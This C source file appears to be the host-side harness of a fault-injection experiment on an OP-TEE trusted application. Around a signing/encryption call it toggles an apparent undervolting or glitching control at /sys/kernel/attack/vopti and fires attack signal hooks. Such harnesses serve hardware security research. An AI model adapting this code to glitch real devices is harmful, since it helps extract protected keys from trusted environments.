#include "host/main.h"
void vopti_mod(char* en){
	FILE* fp=fopen("/sys/kernel/attack/vopti","r+");
    fwrite(en,1,1,fp);
    fclose(fp);
}


TEEC_Result ta_sign(TEEC_Session* sess,char* inbuf,size_t inbuf_len){
    TEEC_Operation op;
    TEEC_Result res;
    uint32_t eo;
    int n;
	memset(&op, 0, sizeof(op));
	op.paramTypes = TEEC_PARAM_TYPES(TEEC_MEMREF_TEMP_INPUT,
					 TEEC_MEMREF_TEMP_OUTPUT,
					 TEEC_NONE, TEEC_NONE);
	op.params[0].tmpref.buffer = inbuf;
	op.params[0].tmpref.size = inbuf_len;
	op.params[1].tmpref.size=0;
	printf("Calling to Prepare out buffer\n");
	res = TEEC_InvokeCommand(sess, TA_ACIPHER_CMD_ENCRYPT, &op, &eo);
	if (eo != TEEC_ORIGIN_TRUSTED_APP || res != TEEC_ERROR_SHORT_BUFFER)
		teec_err(res, eo, "TEEC_InvokeCommand(TA_ACIPHER_CMD_ENCRYPT)");

	op.params[1].tmpref.buffer = malloc(op.params[1].tmpref.size);
	if (!op.params[1].tmpref.buffer)
		err(1, "Cannot allocate out buffer of size %zu",
		    op.params[1].tmpref.size);
	printf("Launching hash and sign process\n");
	signal_attack1();
	vopti_mod("1");
	res = TEEC_InvokeCommand(sess, TA_ACIPHER_CMD_ENCRYPT, &op, &eo);
	if (res)
		teec_err(res, eo, "TEEC_InvokeCommand(TA_ACIPHER_CMD_ENCRYPT)");
	vopti_mod("0");
	signal_attack2();

	printf("Encrypted buffer: ");
	for (n = 0; n < op.params[1].tmpref.size; n++)
		printf("%02x ", ((uint8_t *)op.params[1].tmpref.buffer)[n]);
	printf("\n");

	return res;	 
}